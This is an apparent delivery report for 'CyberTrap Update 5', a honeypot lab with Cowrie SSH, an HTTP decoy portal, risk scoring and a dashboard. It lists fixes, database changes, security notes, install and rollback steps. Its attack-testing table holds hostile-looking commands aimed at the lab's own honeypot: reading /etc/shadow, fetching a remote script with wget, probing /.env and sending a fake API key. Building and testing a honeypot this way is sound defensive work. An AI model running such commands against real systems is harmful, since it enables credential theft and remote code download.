# CyberTrap Update 5 — delivery report

Update 5 improves the existing Update 4 project. It adds no second backend, risk engine, pipeline
or notification system, and no new Python or npm dependencies. The zip contains only new and
changed files. Public mode is implemented but **disabled**: nothing is exposed until you run
`enable-public` yourself.

---

## A. Project summary (plain language)

* **Remote access.** LAN mode for one approved laptop works as before. New: an optional
  **public mode**, so internet users can reach only the two honeypots (8080 and 2222) with no
  VPN, account or domain. There is also a read-only **public IP / CGNAT check**. The dashboard
  and backend stay on 127.0.0.1.
* **Correct attacker IPs.** The gateway's Docker address is no longer scored or shown as an
  attacker. Unmatched gateway traffic is shown as *Pending attribution* until its real client IP
  is known. Docker reusing an address for a test client is handled. Notifications pick up the
  corrected IP.
* **Risk scoring fixed and explained.** Failed-login tiers (+5 / +15 / +25) can no longer stack
  for one attacker. Repeated failures across many connections (hydra style) are now recognised.
  Every score change is stored **before and after**: previous score and level, new score and
  level, change, rule, event type, session, time and a sentence of explanation. The dashboard
  explains every classification ("Classified High because the final score 55 is in the High band
  (41–70)").
* **Terminal risk warnings.** The live pipeline prints `[CYBERTRAP RISK UPDATE]` blocks, with a
  red warning when an attacker reaches High or Critical. No passwords, keys, cookies or tokens
  are printed.
* **Reliable live pipeline.** `live_pipeline.sh start | status | logs | stop | restart`, a
  persistent rotated log, errors shown with the last error message, and safe restarts (tested:
  restarting adds no records).
* **Better notifications.** Only important stored events now: repeated failed logins,
  suspicious SSH commands and HTTP requests, decoy views and downloads, honeytoken triggers, and
  sessions or attackers reaching High or Critical. Each shows IP, time, session and risk
  score/level, and can be marked read on its own.
* **Secrets masked.** The planted key is shown as `[HT-001 redacted]` everywhere on the dashboard,
  in notifications, reports and terminal output, including commands typed in Cowrie.
* **Dashboard.** Overview counters (including decoy accesses and downloads, High and Critical
  sessions); Live Monitoring pipeline status and *Risk updates*; Sessions start and end times;
  Attackers failed-login count and protocols; Deception risk contribution and session risk;
  Lab Management remote-access panel; Settings system health; Reports decoy/honeytoken table and
  risk changes (PDF and CSV).
* **Backup and docs.** `scripts/backup_project.sh`, a rewritten step-by-step `RUN_WEBSITE.md`,
  `docs/PUBLIC_ACCESS.md` and a root `README.md`.

## Part 1 findings (inspection of Update 4)

Event path: Cowrie / HTTP portal → (ingress gateway log) → `export_logs.sh` → `run_pipeline.sh`
(collector → deception engine → lab manifest → intelligence → rule engine → ML → attacker risk →
notifications) → SQLite → Flask API + SSE → React dashboard. `live_pipeline.sh` repeats
export + analysis every 5 s.

Problems found and fixed:

| # | Problem in Update 4 | Fix in Update 5 |
|---|---|---|
| 1 | Attacker risk could add `failed_single` +5, `failed_multiple` +15 and `failed_burst` +25 together (from different sessions) | Failed-login rules form one family; exactly one tier per protocol |
| 2 | Repeated failures were counted per session only: one guess per connection was never "repeated" | The attacker tier uses all failures of the IP with the same thresholds |
| 3 | Risk history kept only score and level | Migration 10 adds before/after columns; explanation per change |
| 4 | `run_pipeline.sh --quiet` hid all risk changes in the terminal | `logs/risk_updates.log` and terminal blocks |
| 5 | Sessions not yet matched to the gateway log were scored and notified under the gateway's Docker IP | *Pending attribution*; time-limited gateway periods (Docker reuses addresses) |
| 6 | Notifications kept the gateway IP even after the session was re-attributed | `refresh_attribution()` on every run |
| 7 | The honeytoken value appeared in SSH command evidence, notifications and API responses | `redact_secrets` / `deep_redact` |
| 8 | Gateway rejected anything wider than 256 addresses: no public mode, no public IP or CGNAT diagnostics | `ACCESS_MODE=public`, `enable-public`, `public_ip_check.sh` |
| 9 | Live pipeline: foreground only, no status/stop/log commands, errors only in the last-run file | Subcommands, rotated log, `last_error` in status, stale detection in the dashboard |
| 10 | Live pipeline needed the exec flag on `run_pipeline.sh` (zip extraction drops it). Found during the Update 5 end-to-end test | Called through `bash` |
| 11 | Bell was noisy (every connect/close/failed login) but missed repeated failures and High/Critical | Important events only (single events stay in Live Monitoring) |

## 4.1 Repeated failed logins — exact behaviour

| Question | Answer (from the code, unchanged values) |
|---|---|
| Threshold | **3 or more** failed logins = "repeated" (`REPEATED_FAILURES = 3`). SSH only: **5 or more within 60 s** = brute force (`BURST_FAILURES = 5`, `BURST_WINDOW_SECONDS = 60`, +25; this rule already existed in Update 4). |
| Per session or per IP | **Session risk:** per session (one Cowrie connection, or one HTTP cookie session). **Observed-attacker risk:** per source IP, using the failures of all its sessions in the 30-day window with the same thresholds (new in Update 5). |
| Adds or replaces | **Replaces.** 1–2 failures +5; 3+ gives +15 instead of +5; SSH burst gives +25 instead of both. |
| How often | **Once.** A rule fires at most once per session and once per attacker. More failures never add more points. |
| Protocols combined | **No** for failed logins: the SSH tier and the HTTP tier are separate (`failed_*` and `http_failed_*`). Evidence on both protocols adds the separate `cross_protocol` +10 once. |
| Duplicate events | Imported with unique event keys (`INSERT OR IGNORE`). Re-reading a log or restarting the pipeline never adds an event or a point twice (tested). |

Weights and thresholds are unchanged: failed login +5, repeated +15, probe +10, suspicious
command +20, decoy access +20, honeytoken +30. Levels: 0–20 Low, 21–40 Medium, 41–70 High,
71–100 Critical. Scores are capped at 100.

---

## B. Files

### New

| File | Purpose |
|---|---|
| `README.md` | Project overview and where to start |
| `UPDATE5_NOTES.md` | This report |
| `docs/PUBLIC_ACCESS.md` | Public mode, public IP workflow (no DDNS), CGNAT, router forwarding, external test |
| `scripts/public_ip_check.sh` | Read-only diagnostics: local IPs, interface, router, public IPv4 (ipify / icanhazip), address class, CGNAT warning; writes `logs/public_ip.json` |
| `scripts/backup_project.sh` | Timestamped full backup: project archive, consistent SQLite copy, checksums, restore steps |
| `frontend/src/components/RiskChangeList.tsx` | Before → after risk change list and `ScoreChange` |
| `frontend/src/components/monitoring/PipelineRiskPanel.tsx` | Live Monitoring: pipeline status and Risk updates |
| `frontend/src/components/RemoteAccessPanel.tsx` | Lab Management: mode, published ports, last public IP check, commands |
| `frontend/src/tests/update5.test.tsx` | Classification reason, risk changes, pipeline state, risk notifications, mark one as read |
| `tests/test_update5.py` | 19 tests: events, duplicates, thresholds, tiers, attribution, history, terminal output, notifications, redaction, gateway modes, `remote_access.sh` public/LAN/disable, public IP check, live pipeline control |

### Modified

| File | Change |
|---|---|
| `honeypot/ingress/gateway.py` | `ACCESS_MODE=lan|public`, `DENY_CLIENTS`, `MAX_TOTAL_CONN`, bounded memory, mode in the connection log |
| `scripts/remote_access.sh` | `enable-public` (typed confirmation, refuses exposed admin ports), `disable-public`, `public-ip`; `MODE=` in `logs/remote_access.env`; status shows the mode |
| `scripts/check_remote_access.sh` | Public-mode checks and the client list from the gateway log |
| `scripts/remote_client_check.sh` | Accepts a public IP as well |
| `scripts/live_pipeline.sh` | start/status/logs/stop/restart, PID file, rotated log, last error, risk update printing, no exec-bit dependency |
| `scripts/reset_demo_data.sh` | Also empties `logs/risk_updates.log`; restarts the loop with `live_pipeline.sh start` |
| `run_pipeline.sh` | Calls `export_logs.sh` through `bash` |
| `backend/detection/attacker_risk.py` | Failed-login families, cross-session tiers, pending attribution, before/after history, terminal blocks |
| `backend/detection/risk_config.py` | Thresholds as constants, `FAMILIES`, `RULE_INFO` (event type and reason per rule), richer `describe()` |
| `backend/detection/rule_engine.py` | Uses the shared thresholds; redacts commands in evidence |
| `backend/deception/deception_engine.py` | Shared threshold; redacts commands in alerts |
| `backend/deception/catalog.py` | `redact_secrets`, `deep_redact` |
| `backend/notifications.py` | Important events only; repeated-failure and High/Critical notifications from the risk history; attribution refresh |
| `backend/migrations.py` | Migration 10 (columns only) |
| `backend/reset.py` | Resets the two new notification cursors |
| `backend/api/intel.py` | Lab status (remote access, public IP, pending attribution, stale pipeline), attacker failed logins and pending kind, history details, `recent_risk_changes`, deception risk columns, report deception and risk-change sections |
| `backend/api/queries.py` | Overview counters: decoy accesses/downloads, High and Critical separately |
| `backend/app.py` | `GET /api/risk/changes`; redaction of API responses; CSV report sections |
| `backend/streaming/event_stream.py` | Redacted commands in the live stream |
| `frontend/src/components/NotificationCenter.tsx` | Risk chip (score, level, before → after), full date, mark one as read, explanation |
| `frontend/src/components/RiskBreakdown.tsx` | "Why this classification" sentence |
| `frontend/src/components/attackers/AttackerCard.tsx` | Failed logins, protocols, pending-attribution label |
| `frontend/src/pages/*` (Overview, Monitoring, Sessions, Attackers, AttackerDetail, SessionDetail, Decoys, Honeypots, Settings, Reports) | See section H |
| `frontend/src/api/endpoints.ts`, `hooks/useApi.ts`, `types/api.ts`, `types/attacker.ts`, `utils/risk.ts` | New endpoint, types and helpers |
| `frontend/e2e/fixtures.ts`, `e2e/dashboard.spec.ts` | Mocks and tests for the new panels |
| `tests/test_admin_and_deception.py`, `test_lab_api.py`, `test_live_collection.py` | Migration count 10; notification expectations |
| `RUN_WEBSITE.md`, `docs/SECURITY.md`, `docs/API_DOCUMENTATION.md`, `docs/REMOTE_LAB_SETUP.md`, `docs/DEMO_GUIDE.md`, `docs/IMPLEMENTATION_STATUS.md` | Updated documentation |

Nothing was deleted. The Cowrie configuration, HTTP portal, Dockerfiles, requirements and
`package.json` are unchanged, so no container rebuild, `pip install` or `npm install` is needed.

## C. Database changes

Migration **10** ("before-and-after details in risk history") only **adds columns**:

* `attacker_risk_history` and `session_risk_history` gain `previous_score`, `previous_level`,
  `score_change`, `trigger_rule`, `rules_added`, `rules_removed`, `trigger_event_type`,
  `trigger_session_id`, `trigger_event_time` and `explanation`.
* `session_risk_history` also gains `source_ip` and `factors`.
* Two notification cursors (`risk`, `srisk`) start at the current end, so old history does not
  flood the bell.

No table is dropped and no row is deleted or rewritten. Existing history rows keep their values
(new columns stay empty). Tested on a **copy** of the existing database (schema version 5 → 10):
events 304, sessions 19, HTTP sessions 15 and decoy events 93 were identical before and after.
Update 4 code ignores the extra columns.

## D. Security

| Public-capable (only when you enable it) | Always private |
|---|---|
| TCP 8080 HTTP honeypot, TCP 2222 Cowrie, both through the ingress gateway on the LAN IP | Dashboard 5173 and backend 5000 (127.0.0.1; Vite refuses other hosts; API rejects non-loopback clients), SQLite, real SSH 22, Docker |

* Honeypots stay on the internal `cybertrap_lab` network. The gateway forwards only to the two
  fixed private upstreams. Per-client, new-connection and total limits stay on in both modes.
* Never trusted: `X-Forwarded-For` or any client header. Only the gateway's own log maps
  sessions to client IPs.
* `enable-public` needs typed confirmation and refuses when 5000/5173/4173 listen on a network
  address. The router is never changed by CyberTrap.
* Authentication remains on. No plaintext passwords. Token values are masked. Attacker commands
  run only in Cowrie's emulation.
* `npm audit fix --force` was not run.

## E. Installation (apply Update 5)

**Laptop 1:**

```bash
# 0. Stop the live pipeline, Flask and the dashboard first: press Ctrl+C in each of their terminals
#    (Update 4's live_pipeline.sh has no stop command yet).

# 1. Full backup BEFORE extracting (Update 4 has no backup script yet)
cd ~/Downloads/CyberT
tar --exclude=CyberTrap/venv --exclude=CyberTrap/frontend/node_modules \
    -czf CyberTrap_before_update5_$(date +%Y%m%d_%H%M%S).tar.gz CyberTrap
ls -lh CyberTrap_before_update5_*.tar.gz        # check that the size is reasonable (tens of MB)

# 2. Extract the update over the project (zip root folder is CyberTrap/)
unzip -o CyberTrap_update5.zip -d ~/Downloads/CyberT/
cd ~/Downloads/CyberT/CyberTrap
chmod +x run_pipeline.sh scripts/*.sh scripts/*.py

# 3. Database migration 10 (adds columns only)
source venv/bin/activate
python3 -m backend.migrations                   # [OK] Schema migrations applied: 10 (latest 10)

# 4. From now on, backups are one command
./scripts/backup_project.sh
```

If LAN remote access was already enabled, it keeps working. To get the new gateway code (mode
field in its log), run `./scripts/remote_access.sh disable` and then `enable …` again.

**Laptop 2:** nothing to install (`ssh`, `curl`, a browser). Optional:
`bash remote_client_check.sh <LAPTOP1_IP>`.

## F. Startup (Laptop 1, project folder)

```bash
./scripts/lab_setup.sh                                     # terminal 1
source venv/bin/activate && python3 -m backend.app         # terminal 2 → 127.0.0.1:5000
cd frontend && npm run dev                                 # terminal 3 → http://127.0.0.1:5173
source venv/bin/activate && ./scripts/live_pipeline.sh start
./scripts/live_pipeline.sh status                          # RUNNING …
```

Full details with expected output and fixes: `RUN_WEBSITE.md`.

## G. Attack testing (Laptop 2 → Laptop 1's LAN IP)

LAN mode on Laptop 1: `./scripts/remote_access.sh enable --lan-ip <LAPTOP1_IP> --client <LAPTOP2_IP>`.

| Test | Laptop 2 |
|---|---|
| HTTP failed login (×3) | Browser `http://<LAPTOP1_IP>:8080`, wrong password three times |
| HTTP success | `j.harper@corvane.lab` / `Harbor#2026` (fictional) |
| Decoy view / download | Documents → `customer_records.csv` → view, then Download |
| HTTP probing | `curl http://<LAPTOP1_IP>:8080/.env` |
| Honeytoken | `curl -H "X-API-Key: CYBERTRAP-FAKE-KEY-001" http://<LAPTOP1_IP>:8080/api/v1/integrations/status` |
| SSH failed / success | `ssh -p 2222 root@<LAPTOP1_IP>`: wrong password, then `Corvane@2026` |
| Suspicious commands / decoy | In the fake shell: `cat /etc/shadow`, `wget http://example.com/tool.sh`, `cat /root/config.txt` |

## H. Dashboard verification

| What | Where |
|---|---|
| Counters: events, sessions, unique IPs, failed logins, decoy accesses and downloads, honeytokens, High and Critical sessions | **Overview** cards; recent alerts with risk score and level |
| New events, connection status, pipeline status, *Risk updates* (previous → new, rule, event, session) | **Live Monitoring** |
| Session ID, IP, protocol, start/end, events, score and level, link | **Sessions** |
| Score, classification sentence, triggered rules with points, before/after history | **Session detail** → Explainable session risk |
| IP, sessions, failed logins, protocols, highest risk, observed-attacker risk, recent activity, *Pending attribution* | **Attackers**; history in **Attacker detail** |
| HTTP/SSH decoy activity, views vs downloads, honeytoken with session, IP, time, contribution, session risk | **Deception** |
| Bell: unread count, history, mark one/all read, open session; toasts | top bar |
| Pipeline, database schema 10, remote access mode, public IP | **Settings** → System health; **Lab Management** → Remote access |
| PDF / CSV with events, rules, decoy and honeytoken events, risk changes | **Reports** |
| Terminal `[CYBERTRAP RISK UPDATE]` | `./scripts/live_pipeline.sh logs -f`, or the terminal running `./scripts/live_pipeline.sh` |

## I. Test results (this environment)

Before the changes (Update 4 baseline): backend **119 passed, 1 skipped**; vitest **58/58**.

| Check | Result |
|---|---|
| Backend `pytest tests` | **Passed: 138, skipped 1, failed 0** (geoip2/maxminddb are not installable here; test-only stubs used) |
| Python compile, `bash -n` on every script | Passed |
| Frontend `tsc -b` | Passed |
| Vitest | **Passed 63/63** |
| `vite build` | Passed |
| ESLint | 0 errors (11 react-refresh warnings, as before) |
| Playwright with mocked API (dashboard, error states, investigation) | **Passed 28/28** |
| Real pipeline end-to-end on a temporary copy (real `run_pipeline.sh`, real HTTP portal code, fixture Cowrie and gateway logs, no Docker): start → events stored → risk update printed → honeytoken added live → `30 (Medium) → 60 (High)` warning and High notification → restart added no records | Passed (this test found and fixed problem #10) |
| Migration 10 on a copy of the existing database, row counts preserved | Passed |
| `backup_project.sh` on a copy (checksums verified) | Passed |

Coverage of the 22 requested cases: 1–18, 20 and 22 are automated in `tests/test_update5.py` and
the existing suites. Cases 19 (LAN allowlist) and 21 (dashboard/backend isolation) are covered by
gateway, script and API-guard tests.

**Not run / requires manual testing** (no Docker daemon, second laptop, router or external
network here):

* Real Docker containers, including building the new gateway image.
* Real Cowrie sessions and iptables rules.
* LAN test from Laptop 2.
* Public mode on a real router.
* External test from mobile data.
* `public_ip_check.sh` against the real ipify service (tested with a fake `curl`).
* `npm audit`.

Do not call public access working until the external test in `docs/PUBLIC_ACCESS.md` step 6
succeeds.

## J. Remote access without a domain

```bash
./scripts/remote_access.sh public-ip      # same as: curl -4 https://api.ipify.org; echo  (plus CGNAT check)
```

* Compare the result with the router's WAN IPv4. If they differ, or it is 100.64.x.x, you are
  behind CGNAT and router forwarding will not work. Use a VPS or a tunnel that forwards only
  8080 and 2222.
* Otherwise run `enable-public`, forward TCP 8080 and 2222 to Laptop 1's LAN IP on the router,
  and test from mobile data.
* The public IP changes with every network: repeat the check and share the new
  `http://<PUBLIC_IP>:8080`.
* The detected IP is shown in Lab Management and Settings, always with the note that it does not
  prove reachability.
* Full guide: `docs/PUBLIC_ACCESS.md`.

## K. Known limitations

* Public reachability depends on the router, the ISP (CGNAT) and the network (universities
  usually block incoming connections). It is not verified here.
* Hairpin tests (same Wi-Fi to the public IP) usually show the router's address, not a real
  attacker IP.
* Gateway attribution needs the gateway log. Unmatched sessions stay *Pending attribution* (never
  scored as the gateway). A test client that reused the gateway's Docker address within one hour
  after the gateway's last connection would also be treated as pending.
* Risk notifications and terminal updates are produced by the pipeline round (every 5 s), not
  instantly.
* Old history rows (from before migration 10) have no before/after details.
* GeoIP still needs your own MaxMind database; ML stays an unsupervised anomaly signal, never a
  confirmed detection.

## L. Rollback to Update 4

The code rollback is complete. The database can stay as it is, because migration 10 only added
columns that Update 4 ignores.

```bash
# Laptop 1: stop the pipeline, Flask and the dashboard first
cd ~/Downloads/CyberT/CyberTrap && ./scripts/live_pipeline.sh stop
./scripts/remote_access.sh disable-public        # if public mode was enabled; also remove router rules
cd ~/Downloads/CyberT
mv CyberTrap CyberTrap_update5                   # keep it; nothing is deleted
mkdir CyberTrap && tar -xzf CyberTrap_before_update5_<date>.tar.gz   # recreates CyberTrap/ as it was
cp -a CyberTrap_update5/venv CyberTrap/ 2>/dev/null
cp -a CyberTrap_update5/frontend/node_modules CyberTrap/frontend/ 2>/dev/null
# Optional: keep the events captured after the update
# cp CyberTrap_update5/database/cybertrap.db CyberTrap/database/cybertrap.db
```

Backups made later with `./scripts/backup_project.sh` contain their own restore steps in
`MANIFEST.txt`.
